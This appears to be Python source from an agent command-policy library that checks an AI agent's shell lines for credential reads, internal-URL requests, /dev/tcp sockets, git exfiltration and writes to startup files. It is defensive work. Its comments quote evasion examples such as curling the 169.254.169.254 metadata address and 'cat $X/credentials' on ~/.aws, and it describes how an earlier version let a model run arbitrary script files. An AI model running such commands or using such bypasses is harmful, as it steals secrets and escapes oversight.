        ``-name '?env'`` or ``-name '*.json'`` (``.mcp.json``) does not."""
        if pattern == "~-":
            return ""  # a -regex test: not read
        folded = pattern.casefold()
        if not _EXPANDING & set(folded):
            return self._literal_read(folded)
        if budget is not None:
            budget[0] -= len(folded)
            if budget[0] < 0 or len(folded) > _MAX_GLOB:
                return ""
        names = (g for g in self.read_deny if "/" not in g and not _EXPANDING & set(g))
        return next((g for g in names if _globs_meet(folded, g.casefold(), dots=True)), None)

    def _path_read(
        self,
        text: str,
        globbed: bool,
        directories: list[str] | None,
        *,
        dots: bool = False,
        budget: list[int] | None = None,
    ) -> str | None:
        """The ``read_deny`` glob one path (or shell glob) matches, ``""`` when it is
        relative to a directory not known until the line runs (or climbs above the line's
        own: ``..`` may be a home), else None."""
        if not text:
            return None
        text = _CWD_VARIABLE.sub(lambda m: "~-" if "OLD" in m.group(0) else "~+", text, count=1)
        if text.startswith("~-") or _STACK_TILDE.match(text):
            return ""  # OLDPWD or the directory stack, which the line does not give
        if text.startswith("~+"):
            text = text[2:].lstrip("/") or "."  # the working directory: a relative path
        cwd = _PROC_CWD.match(text)
        if cwd is not None:
            text = text[cwd.end() :].lstrip("/") or "."  # /proc/self/cwd: relative too
        relative = not text.startswith(("/", "~"))
        places = [text, *(f"{here}/{text}" for here in (directories or []) if relative)]
        held = False
        for place in places:
            paths = _read_paths(place)
            climbed = _climbed(place)
            if climbed is not None:
                # Above the line's directory, which may be a home or /: `../../proc/...`
                # is read from / and from a home; a bare name there may be a home.
                held = held or not climbed or ("/" not in climbed and _climbs_twice(place))
                paths += [_read_path("/" + climbed), _read_path("~/" + climbed)] if climbed else []
            for path in dict.fromkeys(paths):
                if _UNPLACEABLE.match(path):
                    return ""
                if budget is not None and globbed and _EXPANDING & set(path):
                    budget[0] -= len(path)
                    if budget[0] < 0:
                        return ""  # more glob text than the check compares in one line
                if globbed and _EXPANDING & set(path):
                    found = self._glob_read(path, dots=dots)
                    held = held or dots  # the line changed how globs expand: held
                else:
                    found = self._literal_read(path)
                if found is not None:
                    return found
        undecided = directories is None or bool(getattr(directories, "undecided", False))
        return "" if held or (relative and undecided) else None

    def _literal_read(self, path: str) -> str | None:
        for form in dict.fromkeys((path, _fold_trailing_dots(path))):
            if self._allowed.match(form):
                continue
            folded = form.casefold()  # `.ſsh` is `.ssh` on APFS; lower() keeps the ſ
            if self._denied.match(folded):  # one pass; the loop only names the glob
                return next(g for g in self.read_deny if fnmatch.fnmatchcase(folded, g.casefold()))
            holder = next(
                (d for d in self._holders if folded == d or folded.endswith(f"/{d}")), None
            )
            if holder is not None:
                return f"{holder}/"
            if self._proc and _PROC_HOLDER.match(folded):
                return "/proc/*/"
        return None

    def _glob_read(self, path: str, *, dots: bool = False) -> str | None:
        """The ``read_deny`` glob some expansion of the shell glob ``path`` can match, and
        no ``read_allow`` glob holds every expansion of.

        A glob whose name ends in a wildcard (``docs/*``, ``src/foo*``) is not counted
        against a glob that names files by suffix alone (``*.env``, ``*.pem``): any name
        could end that way, and refusing every ``cat docs/*`` would refuse ordinary work.
        The denied directories (``~/.ssh/*``, ``~/.aws/*``) still count."""
        if any(_glob_within(path, glob) for glob in self.read_allow):
            return None
        folded = path.casefold()
        open_ended = _open_ended(folded)
        relative = not folded.startswith(("/", "~"))
        found = next(
            (
                glob
                for glob in self.read_deny
                # a relative glob names a file called `~`, never the home (`cat *`)
                if not (relative and glob == "~")
                and (
                    _suffix_meets(folded, glob.casefold(), dots)
                    if open_ended and _names_by_suffix(glob)
                    else _globs_meet(folded, glob.casefold(), dots=dots)
                )
            ),
            None,
        )
        if found is not None:
            return found
        holder = next(
            (
                d
                for d in self._holders
                if _globs_meet(folded, d, dots=dots)
                or (d[0] != "/" and _globs_meet(folded, f"*/{d}", dots=dots))
            ),
            None,
        )
        if holder is None and self._proc and _PROC_HOLDER.match(folded):
            return "/proc/*/"
        return None if holder is None else f"{holder}/"

    def _urls(
        self, walk: _Walk, argument: str
    ) -> tuple[ShellCommandDecision | None, ShellCommandDecision | None]:
        """The hosts the line names (0.21.0): a denial of the first internal one (or of a
        URL whose host cannot be read), and what is held: a host the shell decides when it
        runs, or under ``internal_urls="ask"`` an internal one."""
        if self.internal_urls is None:
            return None, None
        held: ShellCommandDecision | None = None
        named: list[tuple[str, str]] = []
        configured = bool(_CLIENT_CONFIG_VARIABLES & walk.values.keys())
        for argv, fed in zip(walk.raw, walk.feeds, strict=True):
            program = _program(argv[0])
            words = _brace_words(argv, walk.globbed)
            if words is None:
                named.append((program, _UNREADABLE_HOST))
                continue
            named += [(program, host) for host in _host_words(words, walk.dollar)]
            # the same words as bash gives them ($'...'), and with the values the line gives
            # its variables put in (`S=:; curl http${S}//169.254.169.254/`)
            for variant in _url_variants(words, walk):
                if variant is None:
                    named.append((program, _HELD_HOST))
                else:
                    named += [(program, host) for host in _host_words(variant, walk.dollar)]
            # The text a shell the walk does not follow runs (`eval "curl ..."`, `time sh -c
            # '...'`), split as that shell splits it.
            text = _shell_text_words(argv)
            if text:
                dollar = walk.dollar | {token for token in text if "$" in token}
                named += [(program, host) for host in _host_words(["sh", *text], dollar)]
            # A client that is handed hosts (xargs, find -exec, parallel), or that reads a
            # configuration file the line points it at, connects where the policy cannot see.
            clients = {_client(word) for word in (*argv, *text)} - {None}
            if clients and (
                (fed and _client(argv[0]) is not None) or program == "parallel" or configured
            ):
                named.append((program, _HELD_HOST))
        named += [("", host) for host in _value_hosts(walk.values)]
        # bash connects for a redirection to /dev/tcp/HOST/PORT or /dev/udp/HOST/PORT: an
        # internal host is denied, any other is held (a socket no client option shows).
        named += [
            (redirect.program, host)
            for redirect in (*walk.reads, *walk.writes)
            if (match := _BASH_NET.match(_normalized_target(redirect.target))) is not None
            for host in (match.group(1), _HELD_HOST)
        ]
        for program, host in named:
            kind = None if "$" in host else _host_finding(host, self._hosts)
            if (
                host == _UNREADABLE_HOST
                or kind == _UNREADABLE_HOST
                or (program in _NETWORK_CLIENTS and _globs_url(host))
            ):
                detail = f"{_label(program)} names a URL whose host cannot be read"
                rule = "url (unreadable host)"
                return ShellCommandDecision("deny", argument, program, rule, detail), None
            if "$" in host:
                held = held or self._held(
                    argument,
                    program,
                    "url (undecided host)",
                    f"a host {_label(program)} connects to is not known until the shell runs it",
                )
                continue
            if kind is None:
                continue
            detail = f"{_label(program)} names a URL or host with a {kind} address"
            if self.internal_urls == "deny":
                return ShellCommandDecision("deny", argument, program, f"url {kind}", detail), None
            held = held or ShellCommandDecision("ask", argument, program, f"url {kind}", detail)
        return None, held

    def _git_remote(self, walk: _Walk, argument: str) -> ShellCommandDecision | None:
        """``git_remotes``' denial of the first git command in the line that names a remote,
        URL or path not on it (:func:`~agent_airlock._git_remotes.git_remote_finding`), or
        None when it is unset or nothing is refused."""
        if self.git_remotes is None:
            return None
        homes = sorted(walk.assigned & _GIT_CONFIG_HOMES)
        for argv, extended in zip(walk.everything, walk.extended, strict=True):
            program = _program(argv[0]) if argv else ""
            if program.startswith("git-"):  # git-lfs, git-send-pack: `git lfs`, `git send-pack`
                argv = ["git", program[4:], *argv[1:]]
            elif program != "git":
                continue
            detail = git_remote_finding(argv, self.git_remotes, extended=extended)
            if detail is None and homes:
                detail = (
                    f"the line sets {homes[0]}, which changes the config file git reads its "
                    "remotes from, so where git sends the repository is not known"
                )
            if detail is not None:
                return ShellCommandDecision("deny", argument, "git", "git_remotes", detail)
        return None

    def _quantum(self, walk: _Walk, argument: str) -> ShellCommandDecision | None:
        """``quantum_vulnerable``'s verdict on the line (rule ``quantum_vulnerable``), or
        None when it is unset or no command generates a classical key or narrows ssh's key
        exchange (:func:`_quantum_finding`)."""
        if self.quantum_vulnerable is None:
            return None
        found = _quantum_finding(walk)
        if found is None:
            return None
        program, detail = found
        return ShellCommandDecision(
            self.quantum_vulnerable, argument, program, "quantum_vulnerable", detail
        )

    def _script(self, walk: _Walk, argument: str) -> ShellCommandDecision | None:
        """The verdict on a shell running a script file, or None when there is none or an
        allow rule names that file as a literal path (``allow=("sh ./scripts/ci.sh",)``).

        The policy reads the command, never the file it runs, so until 0.10.37 an allow rule
        for the shell (``sh *``) admitted any file: ``sh /tmp/x/cmds.txt`` ran whatever the
        model had written there. It is now treated as an undecided redirect target is:
        asked about when the policy has an ask rule, else denied.
        """
        for argv, script in walk.scripts:
            if (
                script is not None
                and "$" not in script
                and any(
                    rule.matches(argv, anywhere=False)
                    and any(
                        word == script and not _GLOB.intersection(word) for word in rule.words[1:]
                    )
                    for rule in self._rules["allow"]
                )
            ):
                continue
            program = _program(argv[0])
            return ShellCommandDecision(
                "ask" if self._rules["ask"] else "deny",
                argument,
                program,
                "script (unread file)",
                f"`{program}` runs a script file whose contents were not read",
            )
        return None

    @staticmethod
    def _first_match(rule: _Rule, walk: _Walk) -> str | None:
        """The program of the first command in the line ``rule`` matches anywhere in."""
        return next(
            (p for c in walk.everything if (p := rule.matched_program(c)) is not None), None
        )

    def _redirect(
        self, walk: _Walk, argument: str, joined: bool = False
    ) -> ShellCommandDecision | None:
        """The verdict the line's writes come to, or None when none is refused or asked
        about: a target ``redirect_deny`` names and ``redirect_allow`` does not is denied;
        a redirection target the shell decides when it runs is asked about with an ask rule
        in the policy, else denied. Since 1.3.2 the paths writers name in their arguments
        (``_Write.writer``) are read here too, each also as a directory
        (:func:`_directory_glob`), and an undecided one is held as an undecided read is
        (:meth:`_held`). Every target is read in each form the line gives it
        (:func:`_write_texts`: values put in, braces made, a glob as a pattern) and at each
        place (:func:`_write_paths`; a relative one under every directory the line changes
        to, :func:`_working_directories`), and a relative one is held when the line runs it
        in a directory it does not give (``cd "$D"``, ``find -execdir``). ``joined`` picks
        the pass over a source's name inside a writer's destination
        (:class:`_Destination`), which :meth:`_judge` runs after the read check. Nothing is
        checked when ``redirect_deny`` is empty."""
        if not self.redirect_deny:
            return None
        places = _WritePlaces(walk)
        undecided: _Write | None = None
        held: _Write | None = None  # (1.3.2) held as an undecided read is
        for write in walk.writes:
            if write.joined != joined:
                continue
            if (
                joined
                and write.base in self._literal_allow
                and not {_writer_name(write.program), _writer_name(write.operator)} & {"mv", "gmv"}
            ):
                continue  # (1.3.2) `cp x /dev/null` makes no name inside the null device
            texts, unknown = _write_texts(write, walk)
            if unknown and not write.writer:
                texts = []  # a redirection's undecided target is held as before 1.3.2
            for text in texts:
                found = self._write_text(text, write, places)
                if found:
                    return ShellCommandDecision(
                        "deny",
                        argument,
                        write.program,
                        f"redirect {found}",
                        "the command writes to a path it may not write",
                    )
                if found == "":
                    held = held or write
            if unknown and (write.writer or joined):
                held = held or write
            elif unknown:
                undecided = undecided or write
        found_held = []
        if undecided is not None:
            found_held.append(
                ShellCommandDecision(
                    "ask" if self._rules["ask"] else "deny",
                    argument,
                    undecided.program,
                    "redirect (undecided target)",
                    "a redirection target is not known until the shell runs it",
                )
            )
        if held is not None:
            # (1.3.2) asked about when the policy can ask, as an undecided read is
            found_held.append(
                self._held(
                    argument,
                    held.program,
                    "redirect (undecided target)",
                    "a path the command writes is not known until the shell runs it",
                )
            )
        return max(found_held, key=lambda d: _RANK[d.verdict]) if found_held else None

    def _write_text(self, text: str, write: _Write, places: _WritePlaces) -> str | None:
        """The ``redirect_deny`` glob one form of a write target meets (:meth:`_write_glob`,
        or for a glob :meth:`_glob_written`) at any place it may be, ``""`` when it is
        relative to a directory the line does not give, else None (1.3.2)."""
        relative = not text.startswith(("/", "~"))
        here = [text]
        if relative:
            here += [f"{directory}/{text}" for directory in places.directories]
        dots = write.dots or places.dots
        held = False
        for place in here:
            for path in _write_paths(place):
                if _EXPANDING & set(path):
                    found = self._glob_written(path, write, dots)
                else:
                    found = self._write_glob(path, write.writer and write.directory)
                if found:
                    return found
                held = held or found == ""  # a glob past _MAX_GLOB
        if held or (relative and (write.elsewhere or places.directories.undecided)):
            return ""
        return None

    def _write_glob(self, target: str, writer: bool) -> str | None:
        """The ``redirect_deny`` glob a normalized write target meets, or None: as a file,
        unless a ``redirect_allow`` glob admits it, and (1.3.2) for a writer's path also as
        a directory it may write into (:func:`_directory_glob`)."""
        glob = None
        if not self._write_allowed.match(target):
            # Whatever the case: macOS and Windows write ~/.ZSHRC to ~/.zshrc. The allow
            # globs above keep their case, since folding them would admit more. (1.3.2)
            # Folded too, after NFC: APFS reads `.baſhrc` as `.bashrc`.
            lower, *folded = _write_forms(target)
            if self._write_lower.match(lower) or any(
                self._write_folded.match(form) for form in folded
            ):
                glob = next(
                    g
                    for g in self.redirect_deny
                    if fnmatch.fnmatchcase(lower, g.lower())
                    or any(fnmatch.fnmatchcase(form, g.casefold()) for form in folded)
                )
        if glob is None and writer:
            # `mv payload sub/.git`, `tar -xf p.tar -C ~/.ssh`
            glob = _directory_glob(target, self.redirect_deny, self.redirect_allow)
        return glob

    def _glob_written(self, path: str, write: _Write, dots: bool) -> str | None:
        """The ``redirect_deny`` glob some expansion of the shell glob ``path`` meets
        (:func:`_globs_meet`), as a file and for a writer as a directory (the cuts of
        :func:`_glob_cuts`), unless a ``redirect_allow`` glob holds every expansion
        (1.3.2); ``""`` past :data:`_MAX_GLOB`. A name that starts with a wildcard names no
        dot file (bash's ``*`` skips a leading dot), so it is read only with ``dots``: a
        destination so named stays held (``sed -i s/a/b/ *.py`` is asked about, not refused
        for a ``sitecustomize.py`` it might edit), and a source's name lands in a destination
        read already (``cp -r src/* dist/`` is not refused). With ``dots`` such a name stands
        only for the dot files it matches (:func:`_dot_names`): ``find . -name '*.py' -exec
        cp {} out/ ';'`` meets ``.git`` rules, not ``sitecustomize.py``."""
        if len(path) > _MAX_GLOB:
            return ""
        head, slash, name = path.rstrip("/").rpartition("/")
        if name[:1] in ("*", "?", "["):
            if not dots:
                return None
            return next(
                (
                    found
                    for dotted in _dot_names(name)
                    if (found := self._glob_written(head + slash + dotted, write, dots))
                ),
                None,
            )
        if any(_glob_within(path, allowed) for allowed in self.redirect_allow):
            return None
        folded = unicodedata.normalize("NFC", path).casefold()
        glob = next(
            (g for g in self.redirect_deny if _globs_meet(folded, g.casefold(), dots=dots)),
            None,
        )
        if glob is None and write.writer and write.directory:
            glob = next(
                (
                    g
                    for cut, _, g in _glob_cuts(self.redirect_deny)
                    if _globs_meet(folded, cut, dots=dots)
                ),
                None,
            )
        return glob

    def _worst(
        self, walk: _Walk, argument: str, *, ask: tuple[_Rule, str] | None
    ) -> ShellCommandDecision:
        """The verdict an ask rule (if any) and the innermost commands come to: each is
        allowed by an allow rule, else asked about by an ask rule naming it, else
        ``default``. A line with a ``$`` expansion is admitted by no allow rule: its words
        are not known yet. A command carrying one of its program's
        :data:`_ACTION_OPTIONS` (``find -delete``) is judged here even when it is a
        wrapper, and only an allow rule naming those options admits it."""
        verdict: ShellVerdict = "ask" if ask is not None else "allow"
        rule_text, program = (ask[0].text, ask[1]) if ask is not None else ("", "")
        unnamed: frozenset[str] = frozenset()  # the deciding command's unnamed actions
        acting = [
            command
            for command in walk.everything
            if _actions(command) and all(command is not leaf for leaf in walk.leaves)
        ]
        for leaf in [*walk.leaves, *acting]:
            actions = _actions(leaf)
            named = (
                None
                if walk.expands
                else next(
                    (r for r in self._rules["allow"] if r.matches(leaf, anywhere=False)), None
                )
            )
            allowed = named if named is not None and named.names(actions) else None
            leaf_verdict: ShellVerdict = self.default
            if allowed is not None:
                leaf_verdict = "allow"
            elif any(rule.matches(leaf, anywhere=True) for rule in self._rules["ask"]):
                leaf_verdict = "ask"  # an ask rule names it, so the default does not decide
            if _RANK[leaf_verdict] > _RANK[verdict]:
                verdict, rule_text, program = leaf_verdict, "default", _program(leaf[0])
                unnamed = actions if named is not None and allowed is None else frozenset()
            elif not rule_text and allowed is not None:
                rule_text, program = allowed.text, _program(leaf[0])
        detail = {
            "allow": "the command is permitted",
            "ask": f"`{program}` needs approval",
            "deny": f"`{program}` is not on the list of permitted commands",
        }[verdict]
        if unnamed and verdict != "allow":
            options = ", ".join(f"`{o}`" for o in sorted(unnamed))
            detail += f" ({options} needs an allow rule that names it)"
        if walk.expands and rule_text == "default":
            detail += " (a `$` value is not known until the shell runs it)"
        return ShellCommandDecision(verdict, argument, program, rule_text, detail)


@dataclass
class _Walk:
    """Every command a line runs (wrappers and what they launch), the innermost ones, and
    the redirections that write, from the line and from the lines wrappers run."""

    everything: list[list[str]] = field(default_factory=list)
    #: Beside ``everything`` (1.3.0): where each command sits, for :meth:`known_argvs`.
    everything_at: list[tuple[int, ...] | None] = field(default_factory=list)
    leaves: list[list[str]] = field(default_factory=list)
    expands: bool = False
    writes: list[_Write] = field(default_factory=list)
    #: Beside ``leaves``: whether a wrapper adds words to that command when it runs
    #: (``xargs`` appends its input, ``find -exec`` puts a path where ``{}`` is).
    fed: list[bool] = field(default_factory=list)
    #: Shells running a script file, with the file: text the policy never reads (0.10.37).
    scripts: list[tuple[list[str], str | None]] = field(default_factory=list)
    #: Beside ``everything``: whether ``xargs`` adds words to that command when it runs, so
    #: not all of its options are known (0.11.0, for ``quantum_vulnerable``).
    extended: list[bool] = field(default_factory=list)
    #: Every variable the line sets: ``NAME=value`` before a command (``env``'s included)
    #: and ``export`` / ``declare`` operands (0.18.3, for ``git_remotes``).
    assigned: set[str] = field(default_factory=set)
    #: Beside ``everything`` (0.21.0, for the read and URL checks): each command's words as
    #: written, git's global options and the options that name a program included, and
    #: whether a wrapper adds words to it when it runs (``xargs`` input, ``find -exec {}``).
    raw: list[list[str]] = field(default_factory=list)
    feeds: list[bool] = field(default_factory=list)
    #: Beside ``raw``: how many of its words are the command's own, the program and its
    #: options; a wrapper's later words are the command it runs, read there. And the lines
    #: its words name for a shell to run (``git config core.pager 'cat x'``, ``rsync -e``),
    #: walked as commands of their own.
    own: list[int] = field(default_factory=list)
    lines: list[frozenset[str]] = field(default_factory=list)
    #: The values the line gives its variables (``NAME=value`` before a command or alone,
    #: ``export NAME=value``), for the read and URL checks: ``X=~/.aws; cat $X/credentials``.
    values: dict[str, list[str]] = field(default_factory=dict)
    #: The files the line's redirections read (``< file``), and the words the shell still
    #: decides: those with a ``$``, and those it expands against the file system (0.21.0).
    reads: list[_Write] = field(default_factory=list)
    dollar: set[str] = field(default_factory=set)
    globbed: set[str] = field(default_factory=set)
    #: Words holding a ``$'...'`` or ``$"..."`` string, with the text bash gives them, and
    #: the variables the line gives an array (``NAME=(...)``), whose values it does not read.
    decoded: dict[str, str] = field(default_factory=dict)
    arrays: set[str] = field(default_factory=set)
    #: The text of each ``<<<`` here-string: a line handed to the command's stdin.
    herestrings: list[str] = field(default_factory=list)
    #: Each ``NAME=value`` the line assigns (before a command, alone, or through ``export``),
    #: read as a path: the program the variable configures opens it.
    assignments: list[tuple[str, str]] = field(default_factory=list)
    #: The further readings :meth:`ShellCommandPolicy.decide` takes (1.2.0): 1 scans each
    #: ``$'...'`` / ``$"..."`` word as bash gives it, 2 as zsh does (``_Line.mode``), and
    #: both read a command after a shell keyword or a precommand word (``time``, ``!``,
    #: ``{``, ``then``, ``exec``, ``command``) as that command. 0 is the line as written.
    decode: int = 0
    #: Every text a written spelling can have (``_Line.meanings``), for the read checks.
    meanings: dict[str, list[str]] = field(default_factory=dict)
    zsh_differs: bool = False
    #: ``_Line.plain`` of every line the walk scanned (1.2.0).
    plain: set[str] = field(default_factory=set)
    #: Whether a line the walk scanned has a pipe or an input redirection (``<``, ``<<``,
    #: ``<<<``, ``<>``, ``<&``), 1.2.1: a shell su opens there may read its commands from it.
    stdin_fed: bool = False
    #: (1.2.1) Beside ``raw``: where each command sits (:attr:`_Segment.at`; None for an
    #: argv given whole). Beside ``herestrings``: where each sits. Per variable, where the
    #: line surely gives it a value (a plain ``NAME=value`` alone, an ``export NAME=value``,
    #: a ``for NAME in`` list): :meth:`sure_of`. And how many lines the walk numbered.
    raw_at: list[tuple[int, ...] | None] = field(default_factory=list)
    herestring_at: list[tuple[int, ...]] = field(default_factory=list)
    #: Variables a command may set to a value the line does not show (:func:`_reset_variables`).
    reset: set[str] = field(default_factory=set)
    #: A sourced file or an eval of a `$` may set any variable: none is sure (1.2.1).
    reset_all: bool = False
    #: Whether a command's program is input xargs or find puts there (`xargs -I{} {} serve`,
    #: a bare `env` xargs hands words), 1.2.1: the install checks cannot name it.
    input_program: bool = False
    #: With ``lenient_vars`` a ``NAME=value`` that changes the program is dropped, not
    #: refused: ``airlock run`` lists installs that way, and its checks follow ``PATH``.
    lenient_vars: bool = False
    sure: dict[str, dict[tuple[int, ...], tuple[int, ...]]] = field(default_factory=dict)
    line_count: int = 0
    #: (1.3.2) While a ``find`` command's own commands are walked: the name its ``-name``
    #: gives each path it puts where ``{}`` is (:func:`_find_names`).
    find_named: tuple[str, ...] | None = None
    #: :meth:`known_argvs`, worked out once the walk is done (1.3.0).
    _known: list[list[str]] | None = field(default=None, repr=False)
    #: (1.3.0, for :meth:`known_argvs`) where each name is assigned, and where a command
    #: that may reset it or every name sits, per scope, in commands the shell surely runs
    #: in the line's own shell (:attr:`_Segment.loose`): a subshell's, a background job's
    #: or a function body's reset cannot touch the line's value
    assign_places: dict[tuple[str, tuple[int, ...]], list[tuple[int, ...]]] = field(
        default_factory=dict
    )
    reset_places: dict[tuple[str, tuple[int, ...]], list[tuple[int, ...]]] = field(
        default_factory=dict
    )
    reset_all_places: dict[tuple[int, ...], list[tuple[int, ...]]] = field(default_factory=dict)
    #: (1.3.0) each value a name is given, with where: the value at a command is the one
    #: its latest sure assignment gave, and those of the unsure ones between them
    value_places: dict[str, list[tuple[tuple[int, ...], str]]] = field(default_factory=dict)
    #: (1.3.0) a segment's line holds a heredoc body (:attr:`_Segment.body_line`)
    body_line: bool = False
    #: (1.3.1) a value the line gives runs something when make expands it (linear: set as
    #: each value is recorded, never by scanning every value at each make)
    make_risky: bool = False
    _places_sorted: bool = field(default=False, repr=False)
    _name_lengths: list[int] | None = field(default=None, repr=False)

    def next_line(self) -> int:
        """A number for the next line the walk scans (1.2.1)."""
        self.line_count += 1
        return self.line_count

    def changed_names(self) -> frozenset[str]:
        """The variables the line sets, or may set to a value it does not show (1.3.2), by
        name (``DIRSTACK[1]`` is ``DIRSTACK``), ``"*"`` when anything may be set."""
        names = {name.partition("[")[0] for name in self.assigned | self.reset}
        return frozenset(names | ({"*"} if self.reset_all else set()))

    def known_argvs(self) -> list[list[str]]:
        """Each command whose program word is a ``$`` value the line surely gives, with that
        word replaced by each value (1.3.0): ``X=rm; $X -rf /tmp/x`` gives
        ``rm -rf /tmp/x``. A value with spaces is also read split, as an unquoted word is.
        :meth:`ShellCommandPolicy._decide` decides each as a command of its own and keeps
        the worse verdict, so they only add refusals; a value the line may not have set at
        that command (:meth:`set_before`) gives none, and ``default`` still decides."""
        if self._known is not None:
            return self._known
        found: list[list[str]] = []
        seen: set[tuple[str, ...]] = set()
        for argv, at in zip(self.everything, self.everything_at, strict=True):
            word = argv[0] if argv else ""
            if "$" not in word:
                continue
            for form in self._known_forms(word, at):
                split = form.split()
                for words in ([form], split) if len(split) > 1 else ([form],):
                    command = [*words, *argv[1:]]
                    if tuple(command) not in seen:
                        seen.add(tuple(command))
                        found.append(command)
        self._known = found
        return found

    def _usable(self, name: str) -> list[str] | None:
        """The values the line gives ``name``, or None when there are more than the check
        follows or one is itself a ``$`` or a substitution (``Y=$X``)."""
        given = self.values.get(name, [])
        if len(given) > _MAX_VARIANTS or any("$" in v or "`" in v for v in given):
            return None
        return given

    def _values_at(self, name: str, at: tuple[int, ...] | None) -> list[str] | None:
        """What ``$name`` surely holds at ``at`` (1.3.0), or None when nothing sure: the
        value its latest sure assignment before ``at`` gave (:meth:`_latest_sure`), with
        those of any assignment between the two, which may have run. In a line with a
        heredoc body, or when that assignment gave no value the walk read (``export X``),
        every value the line gives, which can only add refusals. None, too, past
        :data:`_MAX_VARIANTS` values or for one holding a ``$`` or a substitution."""
        latest = self._latest_sure(name, at)
        if latest is None or at is None:
            return None
        entries = self.value_places.get(name, [])
        index = bisect.bisect_left(entries, (latest,))
        if self.body_line or index >= len(entries) or entries[index][0] != latest:
            return self._usable(name)
        chosen: list[str] = []
        stop = index + 4 * _MAX_VARIANTS  # past it, every value: linear, and only stricter
        while index < len(entries) and entries[index][0] < at:
            if index >= stop:
                return self._usable(name)
            place, value = entries[index]
            index += 1
            if place != latest and at[: len(place)] == place:
                continue  # the command's own text (`X=ls eval $X`): it runs after
            if "$" in value or "`" in value:
                return None
            if value not in chosen:
                chosen.append(value)
                if len(chosen) > _MAX_VARIANTS:
                    return None
        return chosen

    def _known_forms(self, word: str, at: tuple[int, ...] | None) -> list[str]:
        """``word`` with each ``$NAME`` / ``${NAME}`` (and ``${NAME-WORD}``,
        ``${NAME:-WORD}``, ``${NAME?}``, ``${NAME:+WORD}`` and the like) replaced by what
        the line surely gives it at ``at``; [] when an expansion has nothing sure, or the
        word holds another one. A bare name reads as :func:`_expansion_values` does:
        ``$Xm`` (``$X'm'``) may be ``X``'s value then ``m``, and each sure name that is a
        prefix of it counts; an unsure one is skipped. At most :data:`_MAX_KNOWN_FORMS`."""
        if self._name_lengths is None:
            self._name_lengths = sorted({len(name) for name in self.values})
        choices: list[list[str]] = []
        position = 0
        for match in _EXPANSION.finditer(word):
            choices.append([word[position : match.start()]])
            braced, bare = match.group(1), match.group(2)
            given: list[str] = []
            if bare is not None:
                for length in self._name_lengths:
                    if length > len(bare):
                        break
                    key = bare[:length]
                    usable = self._values_at(key, at) if key in self.values else None
                    if usable is not None:
                        given += [value + bare[length:] for value in usable]
            else:
                parsed = _BRACED.fullmatch(braced)
                if parsed is None or parsed.group(1):
                    return []  # ${1}, ${#X}, ${!X}: not read here
                name, rest = parsed.group(2), parsed.group(3)
                usable = self._values_at(name, at)
                if usable is None:
                    return []
                operator = _GIVING.fullmatch(rest) if rest else None
                if rest and operator is None:
                    return []  # ${X%y}, ${X/a/b}, ${X:2}: computed
                colon, kind, other = operator.groups() if operator else ("", "", "")
                if "$" in other or "`" in other:
                    return []
                if kind in ("", "-", "=", "?"):
                    # the value; an empty one under `:-` / `:=` gives the word instead
                    empty = colon and kind in ("-", "=") and "" in usable
                    given = [*usable, *([other] if empty else [])]
                else:  # `+`: the word, when the value is set (and, with `:`, not empty)
                    given = [other] if not colon or any(usable) else []
            if not given:
                return []
            choices.append(given)
            position = match.end()
        choices.append([word[position:]])
        if any("$" in piece for literal in choices[::2] for piece in literal):
            return []
        forms = (
            "".join(parts)
            for parts in itertools.islice(itertools.product(*choices), _MAX_KNOWN_FORMS)
        )
        return [form for form in forms if form and not _EXPANDING & set(form)]

    def _sort_places(self) -> None:
        if not self._places_sorted:
            for places in (
                *self.assign_places.values(),
                *self.reset_places.values(),
                *self.reset_all_places.values(),
            ):
                places.sort()
            for entries in self.value_places.values():
                entries.sort()
            self._places_sorted = True

    def set_before(self, name: str, at: tuple[int, ...] | None) -> bool:
        """Whether ``$name`` at ``at`` surely holds a value the line gave it (1.3.0)."""
        return self._latest_sure(name, at) is not None

    def _latest_sure(self, name: str, at: tuple[int, ...] | None) -> tuple[int, ...] | None:
        """Where the assignment ``$name`` at ``at`` surely takes its value from (1.3.0,
        for :meth:`known_argvs`), or None: its latest assignment before ``at`` in a scope
        that reaches it, in a command the shell surely runs in the line's own shell
        (:attr:`_Segment.loose`), with no such command between them that may reset it
        (``read``, ``unset``, a sourced file, ``eval`` of a ``$``). A reset before that
        assignment, or after ``at``, does not count, and neither does the command whose own
        text ``at`` sits in (``eval $X``: its words are expanded before it runs). In a line
        with a heredoc body no reset counts: the body is scanned as commands, and bash
        never runs it."""
        if at is None or name not in self.values:
            return None
        self._sort_places()
        scopes = [at[:length] for length in range(1, len(at) + 1)]
        latest: tuple[int, ...] | None = None
        for scope in scopes:
            places = self.assign_places.get((name, scope))
            if not places:
                continue
            index = bisect.bisect_left(places, at) - 1
            while index >= 0 and at[: len(places[index])] == places[index]:
                index -= 1
            if index >= 0 and (latest is None or places[index] > latest):
                latest = places[index]
        if latest is None or self.body_line:
            return latest
        for scope in scopes:
            for places in (self.reset_places.get((name, scope)), self.reset_all_places.get(scope)):
                if places and _a_place_between(places, latest, at):
                    return None
        return latest

    def sure_of(self, name: str, at: tuple[int, ...] | None) -> bool:
        """Whether ``$name`` at ``at`` surely has a value the line gives (1.2.1): one the
        same line gave it earlier, in a plain command. Until 1.2.1 any value anywhere in
        the line counted, so ``F=x true; cat "$F"`` read ``x``, which the shell never puts
        in: a prefix assignment sets only the command's environment."""
        if at is None or self.reset_all or name in self.reset:
            return False
        earliest = self.sure.get(name)
        if not earliest:
            return False
        # only a scope that is a prefix of `at` reaches it: one lookup per prefix, not a scan
        # of every assignment (which made a long line quadratic)
        for length in range(1, len(at) + 1):
            given = earliest.get(at[:length])
            if given is not None and given < at:
                return True
        return False

    @classmethod
    def of(
        cls, command: Any, *, decode: int = 0, stdin_fed: bool = False, lenient_vars: bool = False
    ) -> _Walk:
        if isinstance(command, bytes):
            try:
                command = command.decode("utf-8")
            except UnicodeDecodeError as exc:
                raise _Unanalyzable("it is not UTF-8 text") from exc
        walk = cls(decode=decode)
        walk.stdin_fed = stdin_fed
        walk.lenient_vars = lenient_vars
        if isinstance(command, str):
            segments = _segments(command, walk)
        elif isinstance(command, list | tuple) and all(isinstance(a, str) for a in command):
            segments = [list(command)]
        else:
            raise _Unanalyzable(f"it is a {type(command).__name__}, not text or an argv list")
        if not any(_command_words(segment) for segment in segments):
            raise _Unanalyzable("it is empty")
        for segment in segments:
            walk.command(segment, 0)
        return walk

    def command(
        self,
        argv: list[str],
        depth: int,
        fed: bool = False,
        extended: bool = False,
        marker: str | None = None,
        at: tuple[int, ...] | None = None,
        scope: tuple[int, ...] = (),
        beside_walk: bool = False,
    ) -> None:
